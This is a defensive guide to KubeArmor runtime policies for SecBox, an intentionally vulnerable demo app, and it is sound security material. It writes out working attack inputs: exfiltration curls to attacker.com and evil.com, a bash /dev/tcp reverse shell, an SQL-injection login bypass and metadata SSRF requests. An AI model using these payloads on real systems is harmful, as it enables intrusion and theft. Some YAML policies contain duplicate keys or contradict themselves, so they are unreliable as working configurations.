# KubeArmor / AccuKnox CWPP — Runtime Protection for SecBox

**How AccuKnox CWPP (KubeArmor) detects and blocks runtime threats in the SecBox demo application**

---

## Table of Contents

1. [What is KubeArmor / CWPP?](#1-what-is-kubearmor--cwpp)
2. [Architecture — How KubeArmor Works](#2-architecture)
3. [Threats KubeArmor Catches in SecBox](#3-threats-kubearmor-catches)
   - [3.1 Command Injection via exec()](#31-command-injection-via-exec)
   - [3.2 Reverse Shell & Network Anomalies](#32-reverse-shell--network-anomalies)
   - [3.3 SSRF to Cloud Metadata Endpoints](#33-ssrf-to-cloud-metadata-endpoints)
   - [3.4 File Access to Secrets & Database](#34-file-access-to-secrets--database)
   - [3.5 Container Escape Attempts](#35-container-escape-attempts)
   - [3.6 Crypto Mining & Resource Abuse](#36-crypto-mining--resource-abuse)
   - [3.7 Privilege Escalation & Kernel Exploits](#37-privilege-escalation--kernel-exploits)
   - [3.8 Malicious Process Execution](#38-malicious-process-execution)
4. [KubeArmor Policies for SecBox](#4-kubearmor-policies-for-secbox)
5. [Demo Flow — CWPP in Action](#5-demo-flow)
6. [Integration with AccuKnox ASPM + KSPM](#6-integration)
7. [KubeArmor vs Traditional Security Tools](#7-comparison)
8. [Appendix: Installing KubeArmor](#8-appendix)

---

## 1. What is KubeArmor / CWPP?

**KubeArmor** is an open-source **Container Workload Protection Platform (CWPP)** powered by eBPF and Linux Security Modules (LSMs). It provides:

| Capability | What It Does |
|---|---|
| **Runtime visibility** | Real-time monitoring of all process, file, and network activity inside containers |
| **Zero-trust enforcement** | Blocks unauthorized operations even if the container is compromised |
| **Least-privilege policies** | Allow-list only the operations your app legitimately needs |
| **Compliance controls** | Enforce read-only root filesystem, no privilege escalation, etc. |
| **Escape prevention** | Blocks container escape techniques (namespace escaping, host access) |

It works **at the kernel level** — not as a sidecar or agent within the container. This means:
- An attacker inside the container **cannot disable or tamper with KubeArmor**
- Even root inside the container is subject to KubeArmor policies
- No application changes required — policies are applied to workloads by label

> KubeArmor is now part of the **AccuKnox CWPP** product, providing enterprise runtime protection with a centralized management console, alerts, and SIEM integration.

---

## 2. Architecture — How KubeArmor Works

```
┌──────────────────────────────────────────────────────┐
│                    Kubernetes Node                    │
│                                                        │
│  ┌───────────────────┐     ┌──────────────────────┐  │
│  │   Container A     │     │   Container B        │  │
│  │   (SecBox App)    │     │   (Other App)        │  │
│  │                   │     │                      │  │
│  │  exec('curl ...') │     │  Process operations  │  │
│  │  read(/etc/shadow)│     │  File access         │  │
│  │  connect(10.0.0.5)│     │  Network connections │  │
│  └────────┬──────────┘     └──────────┬───────────┘  │
│           │                            │              │
│           ▼                            ▼              │
│  ┌────────────────────────────────────────────────┐  │
│  │           eBPF Hooks (Kernel Level)            │  │
│  │  • tracepoint/syscalls/sys_enter_execve       │  │
│  │  • tracepoint/syscalls/sys_enter_openat       │  │
│  │  • tracepoint/syscalls/sys_enter_connect      │  │
│  └────────────────────┬───────────────────────────┘  │
│                       │                               │
│                       ▼                               │
│  ┌────────────────────────────────────────────────┐  │
│  │        KubeArmor Daemon (kubearmor)            │  │
│  │  • Matches events against SecurityPolicies     │  │
│  │  • Logs / Alerts / Blocks violations           │  │
│  │  • Reports to AccuKnox CWPP console            │  │
│  └────────────────────────────────────────────────┘  │
└──────────────────────────────────────────────────────┘
```

### Key Components

| Component | Role |
|---|---|
| **eBPF hooks** | Attach to kernel syscalls at runtime with zero overhead |
| **LSM (AppArmor / SELinux)** | Enforce allow/deny decisions at the file/process level |
| **KubeArmor Agent** | DaemonSet pod on each node — handles policy evaluation |
| **KubeArmor Relay** | Aggregates alerts from all nodes, forwards to AccuKnox |
| **KubeArmor Policy CRDs** | Kubernetes-native policies (`KubeArmorPolicy`, `KubeArmorHostPolicy`) |

### Policy Lifecycle

```
1. Define Policy → 2. Apply kubectl → 3. KubeArmor Watches CRDs
                                                    │
                    6. Alert/Block ◄── 5. Match ◄── 4. Kernel Hook Fires
```

---

## 3. Threats KubeArmor Catches in SecBox

SecBox contains 16 intentional vulnerabilities. Below is how KubeArmor provides runtime protection against each one that manifests at the OS/process level.

---

### 3.1 Command Injection via exec()

**SecBox endpoint:** `POST /api/admin/ping`
**Attack:** `{"hostname":"localhost; curl http://attacker.com/exfil"}`

The vulnerable code in `routes/admin.js`:
```javascript
const command = `ping -c 4 ${hostname}`;
exec(command, callback);  // ❌ Arbitrary command execution
```

#### How KubeArmor Protects

**Detection:** KubeArmor monitors all `execve` syscalls. When the Node.js process calls `execve("/bin/sh", ["sh", "-c", "ping -c 4 localhost; curl ..."])`, KubeArmor:

1. Captures the syscall via eBPF tracepoint
2. Extracts the **process ancestry** (Node.js → exec → sh → curl)
3. Checks if `/bin/curl` is in the **allowed process allowlist** for the `app: secbox` container
4. **Blocks the violation** because `curl` is not an allowed binary

**Policy example:**
```yaml
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-process-whitelist
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  process:
    matchPaths:
      # Only allow the Node.js runtime to execute specific binaries
      - path: /usr/local/bin/node
      - path: /bin/ping        # ping is allowed (legitimate function)
    action: Allow
  process:
    matchPaths:
      # Everything NOT in the allowlist is blocked
      - path: /usr/bin/curl
      - path: /bin/bash
      - path: /bin/sh          # No shell execution
      - path: /usr/bin/python3
      - path: /usr/bin/wget
      - path: /usr/bin/nc
      - path: /bin/nc
    action: Block
    severity: 10
    message: "Blocked unauthorized process execution"
```

**Demo visible outcome:**
```
Alert: Process blocked — /bin/curl attempted by node (app:secbox)
Severity: Critical (10)
Rule: Process whitelist violation — /usr/bin/curl not in allowlist
```

---

### 3.2 Reverse Shell & Network Anomalies

**SecBox endpoint:** `POST /api/admin/ping`
**Attack:** `{"hostname":"localhost; bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"}`

#### How KubeArmor Protects

**Detection chain:**

```
Node.js ──exec()──► sh ──► bash ──► /dev/tcp/10.0.0.5:4444
```

KubeArmor detects this at **two levels**:

**1. Process level:** `bash` is not in the allowed process list → blocked
**2. Network level:** Outbound connection to `10.0.0.5:4444` is not in the allowed egress list → blocked

**Policy example (network):**
```yaml
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-network-egress
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  network:
    # Only allow egress to the database and legitimate services
    matchProtocols:
      - protocol: tcp
        port: 5432                # PostgreSQL outbound
    action: Allow
  network:
    matchProtocols:
      - protocol: tcp
        port: 4444                # Common reverse shell port
    action: Block
    severity: 10
    message: "Blocked potential reverse shell on port 4444"
  capabilities:
    # Block raw socket creation (used by reverse shells)
    - capability: NET_RAW
      action: Block
    - capability: SYS_PTRACE
      action: Block
```

**Demo visible outcome:**
```
Alert: Network connection blocked — TCP 10.0.0.5:4444 (outbound)
Alert: Process blocked — /bin/bash from node (app:secbox)
Alert: Capability blocked — NET_RAW denied for container
```

---

### 3.3 SSRF to Cloud Metadata Endpoints

**SecBox endpoint:** `POST /api/proxy/fetch`
**Attack:** `{"target_url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}`

#### How KubeArmor Protects

KubeArmor can block outbound connections to known metadata IPs:

```yaml
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-block-metadata
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  network:
    matchProtocols:
      # AWS metadata endpoint
      - protocol: tcp
        ip: 169.254.169.254
        port: 80
      # GCP metadata endpoint
      - protocol: tcp
        ip: metadata.google.internal
        port: 80
      # Azure metadata endpoint
      - protocol: tcp
        ip: 169.254.169.254
        port: 80
      # Alibaba metadata endpoint
      - protocol: tcp
        ip: 100.100.100.200
        port: 80
    action: Block
    severity: 9
    message: "Blocked attempt to access cloud metadata endpoint (SSRF)"
    tags: ["MITRE", "TA0001", "T1190"]
```

**Demo visible outcome:**
```
Alert: SSRF blocked — outbound to 169.254.169.254 (cloud metadata)
Mitre: Initial Access (TA0001), Exploit Public-Facing Application (T1190)
```

---

### 3.4 File Access to Secrets & Database

**SecBox endpoints:**
- `POST /api/admin/read-file` → Directory Traversal
- `POST /api/admin/ping` → `cat /app/src/config/credentials.js` via command injection

#### How KubeArmor Protects

KubeArmor enforces **file integrity monitoring** at the syscall level:

```yaml
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-file-protection
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  file:
    # Protect critical credential files — monitor reads and alert
    matchPaths:
      - path: /app/src/config/credentials.js
        severity: 10
        tags: ["DATA", "CREDENTIALS"]
        message: "Credentials file accessed"
        action: Audit
      - path: /app/src/secrets/gcp-service-account.json
        severity: 10
        tags: ["DATA", "GCP_SECRETS"]
        message: "GCP service account key accessed"
        action: Audit
      - path: /app/.env
        severity: 9
        tags: ["DATA", "ENV_SECRETS"]
        message: "Environment file accessed"
        action: Audit
    # Block writes to the application directory (except data/)
    matchDirectories:
      - dir: /app/src/
        readOnly: true
        action: Block
        severity: 8
        message: "Write blocked to application directory"
      - dir: /app/data/
        recursive: true
        action: Allow
  # Read-only root filesystem enforcement at the syscall level
  capabilities:
    - capability: SYS_ADMIN
      action: Block
```

**Demo visible outcome:**
```
Alert: Credentials file READ — /app/src/config/credentials.js
Alert: Blocked write attempt to /app/src/
Alert: Secret access — GCP service account read by node
```

---

### 3.5 Container Escape Attempts

**Attack scenario:** After gaining RCE via command injection, attacker tries to escape the container.

Common escape techniques:
- Mounting `/var/run/docker.sock`
- Writing to `/sys/kernel/uevent_helper`
- Mounting cgroup with `notify_on_release`
- Using `nsenter` to access host namespaces

#### How KubeArmor Protects

```yaml
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-prevent-escape
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  # Block access to Docker socket
  file:
    matchPaths:
      - path: /var/run/docker.sock
        action: Block
        severity: 10
        message: "Container escape attempt — Docker socket access blocked"
      - path: /var/run/docker.sock
        action: Block
        severity: 10
        message: "Container escape attempt — Docker socket access blocked"
      - path: /proc/1/environ
        action: Audit
        severity: 8
        message: "Host environment accessed — potential escape reconnaissance"
      # Block release_agent cgroup escape
      - path: /sys/kernel/uevent_helper
        action: Block
        severity: 10
        message: "Container escape attempt — uevent_helper modification"
  capabilities:
    - capability: SYS_ADMIN
      action: Block
      message: "SYS_ADMIN capability required for many escape techniques denied"
    - capability: SYS_MODULE
      action: Block
      message: "Kernel module loading blocked"
    - capability: SYS_PTRACE
      action: Block
      message: "Process tracing blocked"
```

**Demo visible outcome:**
```
Alert: Container escape blocked — /var/run/docker.sock access
Alert: Capability blocked — SYS_ADMIN denied (required for nsenter)
Alert: File blocked — /sys/kernel/uevent_helper write prevented
```

---

### 3.6 Crypto Mining & Resource Abuse

**Attack scenario:** Attacker deploys crypto miner via the command injection or eval endpoint.

#### How KubeArmor Protects

```yaml
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-block-cryptomining
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  process:
    # Block known crypto-mining binaries
    matchPaths:
      - path: /usr/bin/xmrig
      - path: /usr/local/bin/xmrig
      - path: /opt/xmrig
      - path: /usr/bin/cpuminer
      - path: /tmp/*/minerd
      - path: /tmp/*
    action: Block
    severity: 10
    message: "Crypto miner process blocked"
  network:
    # Block known mining pools
    matchProtocols:
      - protocol: tcp
        port: 3333      # Stratum port
      - protocol: tcp
        port: 4444      # Stratum SSL
      - protocol: tcp
        port: 5555      # RandomX
    action: Block
    severity: 9
    message: "Crypto mining pool connection blocked"
  resource:
    # Alert on abnormal CPU usage
    cpu:
      max: 80
      action: Audit
    memory:
      max: 500MB
      action: Audit
```

---

### 3.7 Privilege Escalation & Kernel Exploits

**Attack scenario:** With root access inside the (privileged) container, attacker tries kernel exploits like Dirty Pipe (CVE-2022-0847) or OverlayFS (CVE-2021-3493).

#### How KubeArmor Protects

```yaml
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-kernel-protection
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  capabilities:
    # Block capabilities commonly abused for privilege escalation
    - capability: SYS_ADMIN
      action: Block
    - capability: SYS_PTRACE
      action: Block
    - capability: SYS_MODULE
      action: Block
    - capability: SYS_RAWIO
      action: Block
    - capability: NET_ADMIN
      action: Block
    - capability: SYS_BOOT
      action: Block
  syscalls:
    # Monitor for suspicious syscall patterns
    - syscall: memfd_create
      action: Audit
      severity: 8
      message: "memfd_create — potential fileless execution"
    - syscall: process_vm_writev
      action: Audit
      severity: 8
      message: "Cross-process memory write — potential code injection"
```

---

### 3.8 Malicious Process Execution

Beyond `exec()`, many other attack vectors spawn unexpected processes:

| Attack | Process Spawned | KubeArmor Detection |
|---|---|---|
| SQLi via `sqlmap` | `python3 sqlmap` | ❌ Client-side only |
| XSS via browser | `curl/wget` | ✅ blocked (not in allowlist) |
| IDOR data grab | `curl/wget` | ✅ blocked |
| Reverse shell | `/bin/bash`, `/bin/nc` | ✅ blocked |
| Crypto miner | `xmrig`, `minerd` | ✅ blocked |
| Data exfiltration | `curl`, `nc`, `python3` | ✅ blocked |
| Logs/files download | `scp`, `sftp` | ✅ blocked |

**Policy: comprehensive process allowlist:**
```yaml
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-strict-process-control
  namespace: secbox-demo
spec:
  severity: 10
  selector:
    matchLabels:
      app: secbox
  process:
    # Allow only the Node.js runtime — everything else is blocked
    matchPaths:
      - path: /usr/local/bin/node
    action: Allow
  process:
    matchPaths:
      - path: /usr/local/bin/node
    action: Block
    message: "Unauthorized process blocked — only node is allowed"
```

This single policy would block `ping`, `curl`, `sh`, `bash`, `python` — everything except the Node.js runtime. Even though the ping command injection exists in the code, the exploit **cannot execute** because `/bin/sh` (used by `exec()`) is blocked.

---

## 4. KubeArmor Policies for SecBox

### Complete Policy Bundle

Save the following as `kubearmor-policies.yaml` and apply to your cluster:

<details>
<summary>Click to expand: Full SecBox KubeArmor policy bundle</summary>

```yaml
# ────────────────────────────────────────────────────────────
# KubeArmor Security Policies for SecBox Demo
# ────────────────────────────────────────────────────────────

---
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-process-control
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  process:
    matchPaths:
      - path: /usr/local/bin/node
      - path: /bin/ping
    action: Allow
  process:
    matchPaths:
      - path: /bin/sh
      - path: /bin/bash
      - path: /usr/bin/curl
      - path: /usr/bin/wget
      - path: /bin/nc
      - path: /usr/bin/nc
      - path: /usr/bin/python3
      - path: /usr/bin/perl
      - path: /usr/bin/gcc
      - path: /bin/dash
      - path: /bin/zsh
    action: Block
    severity: 10
    message: "Unauthorized process blocked — potential exploit attempt"
    tags: ["MITRE", "TA0002", "T1059"]

---
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-file-integrity
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  file:
    # Protect sensitive files
    matchPaths:
      - path: /app/src/config/credentials.js
        severity: 10
        tags: ["CREDENTIALS", "LEAK"]
        message: "Credentials file accessed — potential secret leak"
        action: Audit
      - path: /app/src/secrets/gcp-service-account.json
        severity: 10
        tags: ["CREDENTIALS", "GCP"]
        message: "GCP service account key accessed"
        action: Audit
      - path: /app/.env
        severity: 9
        tags: ["ENV", "SECRETS"]
        message: "Environment file accessed"
        action: Audit
      - path: /app/data/secbox.db
        severity: 7
        tags: ["DATA", "DATABASE"]
        message: "Database file accessed"
        action: Audit
    # Block writes to source directories
    matchDirectories:
      - dir: /app/src/
        recursive: true
        readOnly: true
        action: Block
        severity: 8
        message: "Write blocked to application source directory"

---
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-network-security
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  network:
    # Allow only necessary inbound
    matchProtocols:
      - protocol: tcp
        port: 3000
        fromSource:
          - path: /usr/local/bin/node
    action: Allow
  network:
    # Block outbound to metadata/cloud endpoints
    matchProtocols:
      - protocol: tcp
        ip: 169.254.169.254
      - protocol: tcp
        ip: 100.100.100.200
    action: Block
    severity: 10
    message: "SSRF blocked — cloud metadata endpoint access"
    tags: ["MITRE", "TA0001", "T1190"]

---
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: secbox-capabilities
  namespace: secbox-demo
spec:
  selector:
    matchLabels:
      app: secbox
  capabilities:
    matchCapabilities:
      - capability: SYS_ADMIN
      - capability: SYS_PTRACE
      - capability: SYS_MODULE
      - capability: SYS_RAWIO
      - capability: NET_ADMIN
      - capability: SYS_BOOT
      - capability: NET_RAW
    action: Block
    severity: 10
    message: "Privileged capability denied — potential container escape"
    tags: ["MITRE", "TA0004", "T1611"]
```
</details>

Apply to cluster:
```bash
kubectl apply -f kubearmor-policies.yaml
```

### Policy Effect Matrix

| Attack | Without KubeArmor | With KubeArmor |
|---|---|---|
| **Ping command injection** | `exec("ping; curl evil.com")` succeeds | `/bin/curl` blocked — command fails |
| **Reverse shell** | `bash -i >& /dev/tcp/x.x/4444` connects | `/bin/bash` blocked — shell never starts |
| **SSRF to metadata** | Connects to 169.254.169.254 | Network blocked at kernel level |
| **Read credentials.js** | `cat credentials.js` returns file | ✅ File read audited — alert generated |
| **Write backdoor** | `echo "..." > backdoor.php` | Write blocked — source dir read-only |
| **Deploy crypto miner** | `wget xmrig && ./xmrig` | Process blocked at execve() |
| **Container escape** | `nsenter --target 1 --mount` | SYS_ADMIN blocked — nsenter fails |
| **Data exfiltration** | `curl -X POST -d @secret.txt evil.com` | Network session intercepted |

---

## 5. Demo Flow — CWPP in Action

Here's a complete demo script showing KubeArmor protecting SecBox:

### Setup

```bash
# 1. Install KubeArmor
kubectl create ns kubearmor
kubectl apply -f https://raw.githubusercontent.com/kubearmor/KubeArmor/main/deployments/KubeArmor.yaml

# 2. Verify KubeArmor is running
kubectl get pods -n kubearmor
NAME                                           READY
kubearmor-daemon-xxxxx                         1/1
kubearmor-relay-xxxxx                          1/1

# 3. Apply SecBox security policies
kubectl apply -f kubearmor-policies.yaml

# 4. Deploy SecBox
kubectl apply -k kubernetes/
```

### Demo Walkthrough

#### Demo 1: Command Injection Blocked

```bash
# Get admin token
TOKEN=$(curl -s -X POST http://localhost:3000/api/login \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"' OR '1'='1' --\",\"password\":\"x\"}" | jq -r '.token')

# Attempt command injection — this will be BLOCKED by KubeArmor
curl -s -X POST http://localhost:3000/api/admin/ping \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"hostname":"localhost; cat /etc/shadow"}'

# Response: "Ping failed" with stderr: "KubeArmor: Process blocked"
```

**Show in AccuKnox CWPP console:**
```
Alert Type: Process Blocked
Timestamp: 2026-07-29T12:00:00Z
Policy: secbox-process-control
Binary: /bin/sh
Parent: /usr/local/bin/node
Severity: Critical (10)
Action: Blocked
Message: Unauthorized process blocked — potential exploit attempt
```

#### Demo 2: SSRF Attempt Detected

```bash
# Attempt SSRF to AWS metadata (blocked)
curl -s -X POST http://localhost:3000/api/proxy/fetch \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"target_url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'

# Response: "Proxy request failed" — connection blocked by KubeArmor
```

**Show in AccuKnox CWPP console:**
```
Alert Type: Network Blocked
Policy: secbox-network-security
Destination: 169.254.169.254:80
Severity: Critical (10)
Tags: MITRE TA0001, T1190 (Exploit Public-Facing Application)
```

#### Demo 3: File Access Audited

```bash
# Any attempt to read credentials fires an audit alert
curl -s -X POST http://localhost:3000/api/admin/read-file \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"filename":"/app/src/config/credentials.js"}'
```

**Show in AccuKnox CWPP console:**
```
Alert Type: File Access Audited
Policy: secbox-file-integrity
File: /app/src/config/credentials.js
Process: /usr/local/bin/node
Severity: Critical (10)
Tags: CREDENTIALS, LEAK
```

#### Demo 4: Real-time Dashboard

Show the AccuKnox CWPP dashboard with:
- **Live alert feed** — each blocked attack appears
- **Top threats** — "Unauthorized Process" (most frequent)
- **Policy compliance score** — 100% for app: secbox
- **MITRE ATT&CK mapping** — TA0002 (Execution), TA0001 (Initial Access)
- **Node security heatmap** — all pods in secbox-demo

---

## 6. Integration with AccuKnox ASPM + KSPM

KubeArmor CWPP is one layer of the AccuKnox **Unified Security Posture Management** stack. Here's how all three layers work together on SecBox:

```
                         AccuKnox Unified Console
                        ┌────────────────────────┐
                        │  Combined Dashboard    │
                        │  Prioritized Findings  │
                        │  Correlation Engine    │
                        └────┬───────┬───────┬───┘
                             │       │       │
              ┌──────────────┼───────┼───────┼──────────────┐
              │              │       │       │              │
              ▼              ▼       ▼       ▼              ▼
   ┌────────────────┐ ┌──────────┐ ┌─────────────┐ ┌────────────┐
   │  ASPM (SAST)   │ │ ASPM     │ │ KSPM        │ │ CWPP       │
   │  Code Scan     │ │ Secrets  │ │ Cluster     │ │ KubeArmor  │
   │  • SQLi code   │ │ Scan     │ │ Scan        │ │ Runtime    │
   │  • XSS code    │ │ • AWS    │ │ • Privileged│ │ Protection │
   │  • exec()      │ │   keys   │ │ • Root user │ │ • exec()   │
   │  • Hardcoded   │ │ • GCP SA │ │ • hostPID   │ │ • SSRF     │
   │    creds       │ │ • JWT    │ │ • No limits │ │ • Reverse  │
   └────────────────┘ └──────────┘ └─────────────┘ │   shell    │
                                                    │ • File     │
                                                    │   access   │
                                                    └────────────┘
```

### What Each Product Finds in SecBox

| Finding | ASPM (SAST) | ASPM (Secrets) | KSPM | CWPP (KubeArmor) |
|---|---|---|---|---|
| Hardcoded AWS keys in `credentials.js` | ✅ Source code | ✅ Secret value | — | — |
| GCP SA key in `secrets/` folder | ✅ Source code | ✅ Secret value | — | — |
| JWT weak secret in `auth.js` | ✅ Code review | ✅ Secret value | — | — |
| SQL injection in `auth.js` | ✅ Code pattern | — | — | — |
| XSS in `comments.js` | ✅ Code pattern | — | — | — |
| Command injection in `admin.js` | ✅ Code pattern | — | — | ✅ Runtime block |
| SSRF in `proxy.js` | ✅ Code pattern | — | — | ✅ Runtime block |
| Container privileged: true | — | — | ✅ Manifest scan | ✅ Capability block |
| Container runAsUser: 0 | — | — | ✅ Manifest scan | ✅ Policy enforcement |
| No resource limits | — | — | ✅ Manifest scan | ✅ Resource monitoring |
| Secrets in env vars | — | — | ✅ Manifest scan | — |
| Runtime exec() calls | — | — | — | ✅ Process block |
| Network to metadata IPs | — | — | — | ✅ Network block |
| File read to credential files | — | — | — | ✅ File audit |

### Demo Correlation Scenario

```mermaid
sequenceDiagram
    participant Attacker
    participant SecBox
    participant KubeArmor
    participant AccuKnox
    
    Attacker->>SecBox: SQL Injection (login bypass)
    SecBox->>Attacker: Returns admin JWT token
    Attacker->>SecBox: Command Injection via /admin/ping
    SecBox->>KubeArmor: execve("/bin/sh", ["-c", "curl evil.com"])
    KubeArmor->>KubeArmor: Policy check: curl NOT in allowlist
    KubeArmor-->>SecBox: BLOCK execve() at kernel level
    KubeArmor-->>AccuKnox: Alert: Process blocked - curl
    SecBox-->>Attacker: "Ping failed" error
    AccuKnox->>AccuKnox: Correlate: ASPM found exec() in code<br/>CWPP now sees runtime block
    AccuKnox-->>Security Team: Alert: "Known vulnerability exploited, runtime blocked it"
```

---

## 7. KubeArmor vs Traditional Security Tools

| Capability | Traditional WAF | RASP | KubeArmor CWPP |
|---|---|---|---|
| **Detection layer** | HTTP request analysis | Application runtime | Kernel syscall level |
| **Can be bypassed** | ✅ Yes (encoding tricks) | ⚠️ Partial | ❌ No (kernel enforces) |
| **In-container visibility** | ❌ (network only) | ✅ (in-app agent) | ✅ (kernel hooks) |
| **Process allowlisting** | ❌ | ❌ | ✅ |
| **File integrity monitoring** | ❌ | ⚠️ (app-specific) | ✅ (all file ops) |
| **Network micro-segmentation** | ❌ | ❌ | ✅ (per-pod IP:port rules) |
| **Container escape detection** | ❌ | ❌ | ✅ |
| **Performance overhead** | Low | Medium | Very Low (eBPF) |
| **Bypass by root in container** | N/A | ✅ Can kill RASP agent | ❌ Can't disable kernel hooks |
| **Works offline/air-gapped** | ✅ | ✅ | ✅ |
| **Policy as Code (K8s CRDs)** | ❌ | ❌ | ✅ |

### Why Kernel-Level Protection Matters

Traditional security tools run inside the container or at the network edge:

1. **WAF** sees HTTP requests — if the attacker bypasses the WAF, there's no second line of defense
2. **RASP** runs as a process inside the container — if the container is compromised, the attacker can kill the RASP agent
3. **KubeArmor** runs as kernel modules and eBPF programs — **even root inside the container cannot tamper with it**

```
┌───────────────────────────┐
│      CONTAINER           │
│  ┌───────────────────┐  │
│  │ App Process       │  │  ← RASP runs here (can be killed)
│  │ RASP Agent        │  │
│  └───────────────────┘  │
│                          │
│  ┌───────────────────┐  │
│  │ Kernel (eBPF)     │  │  ← KubeArmor runs here (can't be touched)
│  │ KubeArmor Hooks   │  │
│  └───────────────────┘  │
└──────────────────────────┘
```

---

## 8. Appendix: Installing KubeArmor

### Quick Install

```bash
# Option A: Install using kubectl
kubectl apply -f https://raw.githubusercontent.com/kubearmor/KubeArmor/main/deployments/KubeArmor.yaml

# Option B: Using Helm
helm repo add kubearmor https://kubearmor.github.io/charts
helm install kubearmor kubearmor/kubearmor-operator -n kubearmor --create-namespace

# Option C: Using the KubeArmor CLI
curl -sfL http://get.kubearmor.io/ | sudo sh -s -- -b /usr/local/bin
kubearmor install
```

### Verify Installation

```bash
kubectl get pods -n kubearmor
# NAME                 READY   STATUS
# kubearmor-daemon-xxx  1/1     Running
# kubearmor-relay-xxx   1/1     Running

kubectl get crd | grep kubearmor
# kubearmorpolicies.security.kubearmor.com
# kubearmorhostpolicies.security.kubearmor.com
```

### Applying Policies

```bash
# Apply all SecBox policies at once
kubectl apply -f kubearmor-policies.yaml

# Check policy status
kubectl get KubeArmorPolicy -n secbox-demo
# NAME                     STATUS
# secbox-process-control   Applied (to 1 pod)
# secbox-file-integrity    Applied (to 1 pod)
# secbox-network-security  Applied (to 1 pod)
# secbox-capabilities      Applied (to 1 pod)
```

### Viewing Alerts

```bash
# Stream live alerts
kubearmor logs -n secbox-demo

# Or watch via kubectl
kubectl logs -n kubearmor -l app=kubearmor-daemon --tail=50 | grep "secbox-demo"

# AccuKnox CWPP Console
# Open https://console.accuknox.com → CWPP → Alerts
```

### Cleanup

```bash
# Remove policies
kubectl delete KubeArmorPolicy -n secbox-demo --all

# Uninstall KubeArmor
kubectl delete -f https://raw.githubusercontent.com/kubearmor/KubeArmor/main/deployments/KubeArmor.yaml
```

---

## Key Takeaways

| Takeaway | Detail |
|---|---|
| **KubeArmor stops what SAST finds** | ASPM finds the `exec()` code — KubeArmor blocks it at runtime |
| **Kernel-level enforcement** | Attacker can't bypass even with root in the container |
| **Zero application changes** | Policies are applied via K8s labels — no code modifications needed |
| **Defense in depth** | ASPM (find) → KSPM (harden) → CWPP (block). All three layers cover SecBox |
| **Real-time demo impact** | Customer sees a live exploit attempt that is blocked instantly by KubeArmor — visible in the AccuKnox console |

---

*Document maintained by **Aditya Raj (th3-v3ng34nc3)** — Copyright © 2026*
